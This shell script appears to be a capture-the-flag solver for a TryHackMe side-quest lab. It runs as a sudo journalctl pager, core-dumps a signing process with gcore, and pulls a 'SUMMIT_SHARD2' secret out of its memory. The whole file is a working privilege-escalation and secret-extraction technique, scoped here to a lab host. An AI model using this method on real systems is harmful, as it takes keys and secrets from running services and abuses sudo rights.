#!/bin/sh
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
# Invoked as the journalctl pager on the in-scope SQ10 signer host.
# The caller supplies SQ10_SIGND_CMD, the exact process command line.
set -eu
umask 077

expected=${SQ10_SIGND_CMD:?set SQ10_SIGND_CMD to the exact signd command line}
account=${SUDO_USER:?run through sudo from the signer account}
pid=
for candidate in $(pgrep -f "$expected"); do
    actual=$(tr '\000' ' ' < "/proc/$candidate/cmdline" 2>/dev/null || true)
    if [ "$actual" = "$expected " ]; then
        pid=$candidate
        break
    fi
done
[ -n "$pid" ] || { printf 'signd process not found\n' >&2; exit 1; }

work=$(mktemp -d /tmp/sq10-signer.XXXXXXXX)
complete=no
cleanup() {
    rm -f -- "$work"/core.* "$work/gcore.log"
    if [ "$complete" != yes ]; then
        rm -f -- "$work/shard-02.txt"
        rmdir -- "$work" 2>/dev/null || true
    fi
}
trap cleanup EXIT
trap 'exit 1' HUP INT TERM

gcore -o "$work/core" "$pid" > "$work/gcore.log" 2>&1
core="$work/core.$pid"
[ -f "$core" ] || { printf 'core dump was not created\n' >&2; exit 1; }
grep -aoE 'SUMMIT_SHARD2:[0-9a-fA-F]{32}' "$core" |
    head -n 1 | cut -d: -f2 > "$work/shard-02.txt"
grep -Eq '^[0-9a-fA-F]{32}$' "$work/shard-02.txt" || {
    printf 'shard marker was not found\n' >&2
    exit 1
}

rm -f -- "$core"
chmod 0600 "$work/shard-02.txt"
chown "$account:$(id -gn "$account")" "$work/shard-02.txt" "$work"
complete=yes
printf 'Private shard file: %s\n' "$work/shard-02.txt" > /dev/tty 2>/dev/null || true
cat > /dev/null
